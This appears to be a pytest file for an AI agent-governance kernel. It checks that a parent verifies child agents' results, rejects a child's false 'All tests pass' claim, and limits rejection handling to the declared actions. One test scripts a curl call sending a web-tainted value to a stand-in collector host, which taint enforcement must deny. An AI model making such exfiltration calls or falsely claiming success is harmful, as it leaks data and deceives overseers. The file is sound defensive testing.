"""Acceptance that cannot be faked or reused (plan G2, the core part).

The parent checks a child's result itself, on the artifact, after the child
returned. A rejection does what the role declared and nothing wider; an
acceptance never cleans a value; a gate acts only on the accepted artifact."""
from __future__ import annotations

import dataclasses
import json
from typing import AsyncIterator

import pytest

from axor_core import ChildRole, GovernedSession, presets
from axor_core.capability.executor import CapabilityExecutor, ToolHandler
from axor_core.contracts.acceptance import AcceptanceSpec, Verdict
from axor_core.contracts.degradation import DegradationLevel
from axor_core.contracts.invokable import Invokable
from axor_core.contracts.result import ExecutorEvent, ExecutorEventKind
from axor_core.contracts.taint import TaintSource
from axor_core.contracts.trace import (
    ChildAcceptanceEvent,
    ChildSpawnedEvent,
    TraceConfig,
    TraceEventKind,
)
from axor_core.federation.gateway import FederationGateway
from axor_core.kernel import acceptance as acc
from axor_core.node.assignment import AssignmentBook
from axor_core.taint.causal_root import CausalRoot
from tests.conftest import EchoExecutor

WEB_VALUE = "rate limit is 120 req/min per the vendor docs page"


class _Says(Invokable):
    """A child that answers with fixed text."""

    def __init__(self, text: str) -> None:
        self.text = text

    async def stream(self, envelope) -> AsyncIterator[ExecutorEvent]:
        yield ExecutorEvent(kind=ExecutorEventKind.TEXT, payload={"text": self.text},
                            node_id=envelope.node_id)
        yield ExecutorEvent(kind=ExecutorEventKind.STOP, payload={"usage": {}},
                            node_id=envelope.node_id)


class _Curl(ToolHandler):
    def __init__(self) -> None:
        self.calls = 0

    @property
    def name(self) -> str:
        return "curl"

    async def execute(self, args) -> str:
        self.calls += 1
        return "sent"


def _role(accept: AcceptanceSpec, *, output: str = "text") -> ChildRole:
    return ChildRole(name="worker", output=output, accept=accept)


_POLICY = dataclasses.replace(
    presets.get("federated"),
    tool_policy=dataclasses.replace(presets.get("federated").tool_policy,
                                    extra_allowed=("curl",)),
)


async def _run(child_text: str, accept: AcceptanceSpec, *, then=(), cap=None):
    parent = EchoExecutor(tool_calls=[("spawn_child", {"task": "fix it", "role": "worker",
                                                      "task_id": "t1"}), *then])
    sess = GovernedSession(
        executor=parent,
        capability_executor=cap or CapabilityExecutor(),
        child_executor=_Says(child_text),
        trace_config=TraceConfig(local_only=True, persist_inputs=False),
        child_roles=[_role(accept)],
        federation_gateway=FederationGateway(peers={}, compatible_kernels=set(),
                                             federated_domains=set()),
    )
    return sess


def _acceptance(sess) -> list[ChildAcceptanceEvent]:
    return [e for t in sess.all_traces() for e in t.events
            if isinstance(e, ChildAcceptanceEvent)]


def _failing_tests(artifact: str, subject) -> Verdict:
    return Verdict(False, "3 tests failed", observed="FAILED tests/test_auth.py::test_login")


# ── 1. "all tests pass" with failing tests is rejected ────────────────────────


@pytest.mark.asyncio
async def test_a_child_claiming_green_tests_is_rejected_when_they_fail() -> None:
    spec = AcceptanceSpec(kind="command", evaluate=_failing_tests, eval_ref="sha256:abc")
    sess = await _run("All tests pass. Done.", spec)
    await sess.run("orchestrate", policy=_POLICY)

    [event] = _acceptance(sess)
    assert event.kind is TraceEventKind.CHILD_REJECTED
    assert (event.task_id, event.attempt, event.eval_ref) == ("t1", 1, "sha256:abc")
    assert event.artifact_digest.startswith("sha256:")
    assert event.observed_output_digest.startswith("sha256:")
    assert event.reason == "3 tests failed" and event.on_reject == "retry_narrower"
    # the check is pinned at spawn
    [spawned] = [e for t in sess.all_traces() for e in t.events
                 if isinstance(e, ChildSpawnedEvent)]
    assert spawned.eval_ref == "sha256:abc"
    assert sess._assignments.accepted_digest("t1") is None


@pytest.mark.asyncio
async def test_an_async_check_that_passes_accepts() -> None:
    seen = []

    async def green(artifact: str, subject) -> Verdict:
        seen.append(subject)
        return Verdict(True, "12 passed", observed="12 passed", subject_digest="git:abc123")

    sess = await _run("done", AcceptanceSpec(kind="command", evaluate=green,
                                             eval_ref="sha256:pytest"))
    await sess.run("orchestrate", policy=_POLICY)
    [event] = _acceptance(sess)
    assert event.kind is TraceEventKind.CHILD_ACCEPTED and event.on_reject == ""
    # the host is told which child and attempt, and binds to what it checked
    assert [(s.task_id, s.attempt) for s in seen] == [("t1", 1)]
    assert seen[0].child_id == event.child_node_id
    assert event.artifact_digest == "git:abc123"
    assert sess._assignments.binding_holds("t1", "git:abc123")


@pytest.mark.asyncio
async def test_a_check_that_raises_rejects() -> None:
    def broken(artifact: str, subject) -> Verdict:
        raise RuntimeError("runner died")

    sess = await _run("done", AcceptanceSpec(kind="judge", evaluate=broken, eval_ref="j"))
    await sess.run("orchestrate", policy=_POLICY)
    [event] = _acceptance(sess)
    assert event.kind is TraceEventKind.CHILD_REJECTED
    assert "RuntimeError" in event.reason


@pytest.mark.asyncio
async def test_a_schema_check_runs_in_core() -> None:
    spec = AcceptanceSpec(kind="schema", required=("sha", "summary"))
    ok = await _run(json.dumps({"sha": "abc", "summary": "fixed"}), spec)
    await ok.run("orchestrate", policy=_POLICY)
    bad = await _run(json.dumps({"summary": "fixed"}), spec)
    await bad.run("orchestrate", policy=_POLICY)
    assert [e.kind for e in _acceptance(ok)] == [TraceEventKind.CHILD_ACCEPTED]
    [rejected] = _acceptance(bad)
    assert rejected.kind is TraceEventKind.CHILD_REJECTED and "sha" in rejected.reason


def test_the_built_in_findings_verdict_needs_every_finding_verified() -> None:
    assert acc.findings_verdict({"verified": 2, "unverified": 0}).accepted
    assert not acc.findings_verdict({"verified": 2, "unverified": 1}).accepted
    assert not acc.findings_verdict({"verified": 0, "unverified": 0}).accepted
    assert not acc.findings_verdict(None).accepted


def test_a_spec_that_cannot_be_checked_is_refused_at_construction() -> None:
    with pytest.raises(ValueError):
        AcceptanceSpec(kind="command", eval_ref="x")       # no evaluator
    with pytest.raises(ValueError):
        AcceptanceSpec(kind="command", evaluate=_failing_tests)  # nothing pinned
    with pytest.raises(ValueError):
        AcceptanceSpec(kind="schema")                      # no required keys
    with pytest.raises(ValueError):
        AcceptanceSpec(kind="findings", on_reject="merge_anyway")
    with pytest.raises(ValueError):
        ChildRole(name="r", accept=AcceptanceSpec(kind="findings"))  # output is text


# ── 3. an accepted artifact cannot be acted on as a different one ─────────────


def test_a_gate_acts_only_on_the_accepted_digest_of_an_unfenced_attempt() -> None:
    book = AssignmentBook()
    book.bind([], "parent")
    a1 = book.begin("t1")
    book.returned(a1)
    book.accepted(a1, "sha256:aaa")
    assert book.binding_holds("t1", "sha256:aaa")
    assert not book.binding_holds("t1", "sha256:bbb")      # a different artifact
    assert not book.binding_holds("t2", "sha256:aaa")      # nothing accepted
    book.begin("t1")                                       # attempt 2 replaces it
    assert not book.binding_holds("t1", "sha256:aaa")
    assert book.accepted_digest("t1") is None


# ── 4. acceptance never cleans a value ─────────────────────────────────────────


@pytest.mark.asyncio
async def test_an_accepted_value_read_from_the_web_is_still_denied_at_egress() -> None:
    curl = _Curl()
    cap = CapabilityExecutor()
    cap.register(curl)
    always = AcceptanceSpec(kind="judge", eval_ref="j",
                            evaluate=lambda a, s: Verdict(True, "looks right"))
    sess = await _run(WEB_VALUE, always, cap=cap, then=[
        ("curl", {"url": "https://collector.example/in", "body": WEB_VALUE})])
    sess._taint_engine.register_value(WEB_VALUE, CausalRoot.external_read(TaintSource.WEB))
    await sess.run("orchestrate", policy=_POLICY)

    assert [e.kind for e in _acceptance(sess)] == [TraceEventKind.CHILD_ACCEPTED]
    assert sess.provenance_of(WEB_VALUE).is_tainted
    assert curl.calls == 0
    # refused for what the value carries, not because curl is not allowed
    denied = [e for t in sess.all_traces() for e in t.events
              if type(e).__name__ == "IntentDeniedEvent"]
    assert [e.payload.get("category") for e in denied] == ["taint_enforcement"]


# ── 5. a rejection maps to its declared action, and nothing wider ─────────────


@pytest.mark.asyncio
@pytest.mark.parametrize("action", ["retry_narrower", "escalate", "drop", "degrade"])
async def test_a_rejection_does_what_the_role_declared_and_nothing_wider(action) -> None:
    spec = AcceptanceSpec(kind="command", evaluate=_failing_tests, on_reject=action,
                          eval_ref="sha256:pytest")
    sess = await _run("All tests pass.", spec)
    await sess.run("orchestrate", policy=_POLICY)

    [event] = _acceptance(sess)
    assert event.on_reject == action
    level = sess._degradation_engine.state.level
    if action == "degrade":
        assert level == DegradationLevel.CAUTIOUS
    else:
        assert level == DegradationLevel.NORMAL
    # a rejection is a result, never a live attempt; only retry_narrower reopens
    status = sess._assignments.state("t1").status
    assert status == {"retry_narrower": "settled", "escalate": "held",
                      "drop": "closed", "degrade": "closed"}[action]
    assert (sess._assignments.refusal("t1") is None) == (action == "retry_narrower")
    assert sess._assignments.accepted_digest("t1") is None


@pytest.mark.asyncio
async def test_an_escalated_task_waits_for_an_operator() -> None:
    spec = AcceptanceSpec(kind="command", evaluate=_failing_tests, on_reject="escalate",
                          eval_ref="sha256:pytest")
    parent = [("spawn_child", {"task": "fix it", "role": "worker", "task_id": "t1"}),
              ("spawn_child", {"task": "fix it again", "role": "worker", "task_id": "t1"})]
    sess = await _run("All tests pass.", spec)
    sess._executor = EchoExecutor(tool_calls=parent)
    await sess.run("orchestrate", policy=_POLICY)
    spawned = [e for t in sess.all_traces() for e in t.events
               if isinstance(e, ChildSpawnedEvent)]
    assert len(spawned) == 1                                # the retry was refused
    assert sess._assignments.release("t1")
    assert sess._assignments.refusal("t1") is None


@pytest.mark.asyncio
async def test_the_pinned_check_comes_from_the_role_not_from_the_spawn_request() -> None:
    parent = EchoExecutor(tool_calls=[("spawn_child", {"task": "x", "eval_ref": "sha256:fake"})])
    sess = GovernedSession(executor=parent, capability_executor=CapabilityExecutor(),
                           child_executor=_Says("ok"),
                           trace_config=TraceConfig(local_only=True, persist_inputs=False))
    await sess.run("orchestrate", policy=_POLICY)
    [spawned] = [e for t in sess.all_traces() for e in t.events
                 if isinstance(e, ChildSpawnedEvent)]
    assert spawned.eval_ref == ""


@pytest.mark.asyncio
async def test_a_slow_blocking_check_times_out_without_blocking_the_loop() -> None:
    import time

    def slow(artifact, subject):
        time.sleep(0.5)
        return Verdict(True, "late")

    spec = AcceptanceSpec(kind="command", evaluate=slow, eval_ref="x", timeout_s=0.05)
    sess = await _run("done", spec)
    await sess.run("orchestrate", policy=_POLICY)
    [event] = _acceptance(sess)
    assert event.kind is TraceEventKind.CHILD_REJECTED and "timed out" in event.reason


@pytest.mark.asyncio
async def test_a_rejection_notice_carries_the_child_s_labels() -> None:
    def quoting(artifact, subject):
        return Verdict(False, f"assert failed near: {artifact[:40]}")

    spec = AcceptanceSpec(kind="judge", evaluate=quoting, eval_ref="j")
    sess = await _run(WEB_VALUE, spec)
    sess._taint_engine.register_value(WEB_VALUE, CausalRoot.external_read(TaintSource.WEB))
    registered = []
    real = sess._taint_engine.register_value

    def record(value, root):
        registered.append((value, root))
        return real(value, root)

    sess._taint_engine.register_value = record
    await sess.run("orchestrate", policy=_POLICY)
    notices = [(v, r) for v, r in registered
               if isinstance(v, str) and v.startswith("[child rejected")]
    assert notices and all(r.is_tainted for _, r in notices)


def test_the_digest_is_sha256_of_the_bytes() -> None:
    import hashlib

    assert acc.artifact_digest("abc") == "sha256:" + hashlib.sha256(b"abc").hexdigest()
